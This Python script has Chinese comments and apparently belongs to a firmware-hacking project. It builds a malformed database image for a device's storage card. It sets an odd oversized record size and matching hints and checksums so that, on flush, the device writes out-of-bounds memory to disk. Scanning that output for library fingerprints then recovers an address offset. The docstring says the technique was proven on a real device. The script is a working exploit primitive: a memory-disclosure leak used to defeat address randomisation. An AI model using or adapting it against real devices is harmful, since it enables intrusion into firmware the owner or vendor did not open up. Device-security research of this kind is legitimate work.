#!/usr/bin/env python3
"""delta 探测卡 DB — 空 DB + Register 路径做内存梳状扫描。

原理(真机已证):
  空 DB(无记录) + CLIP/ 下 N 个真实短片 → FindM4Object 全部未登记
  → PRM4 Register 分支(0xdf6a8) → RegisterM4RecordInfoOnSidb → sidb::Update
  → ConvW 从 HINT 顺序创建记录槽(binary/array/string…)
  → 干净关机 Flush 把各槽位内容(= pool+0x10000+idx*R 处内存读回)落盘
  → 扫描落盘文件找 libmpr 指纹 → delta = 文件偏移 - libmpr文件内偏移

几何: R=0x400001(4MB+1, 奇), HINT=300, count=424
  → 梳齿范围 ≈ [pool+1.23GB, pool+1.71GB], 齿距 4MB, 每齿~4KB 窗口
"""
import struct, sys
sys.path.insert(0, '.')
import gen_db

R, HINT, COUNT = 0x400001, 300, 424
assert R % 2 == 1

def build():
    img = bytearray(gen_db.FILESIZE)
    img[0:16] = gen_db.MAGIC
    struct.pack_into('<H', img, 0x28, 1)
    struct.pack_into('<I', img, 0x2c, gen_db.FILESIZE)
    struct.pack_into('<I', img, 0x30, R)
    struct.pack_into('<I', img, 0x34, 0x9e)
    struct.pack_into('<I', img, 0x38, 0x94)
    struct.pack_into('<I', img, 0x3c, 0x94)
    struct.pack_into('<I', img, 0x40, 0x92)
    struct.pack_into('<I', img, 0x44, COUNT)
    struct.pack_into('<I', img, 0x7c44, HINT)
    # 位图全零 = 无记录; 校验和与 build_card 同源
    for i in range(15):
        struct.pack_into('<I', img, 0x7c00 + 4 * i, gen_db.calc_checksum(img, 0x4000 + i * 0x400, 0x400) % gen_db.MOD_HDR)
    for cko, s, l in ((0x3FFC, 0, 0x3FFC), (0x7FFC, 0x7C40, 0x3BC), (0xBFFC, 0x8000, 0x3FFC), (0xFFFC, 0xC000, 0x3FFC)):
        struct.pack_into('<I', img, cko, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    return bytes(img)

if __name__ == "__main__":
    img = build()
    open("DATABASE.PROBE.BIN", 'wb').write(img)
    print(f"DATABASE.PROBE.BIN ({len(img)}B) R={hex(R)} HINT={HINT} count={COUNT}")
    print(f"梳齿: 槽300@{hex(0x10000+300*R)} … 槽423@{hex(0x10000+423*R)}  齿距4MB")
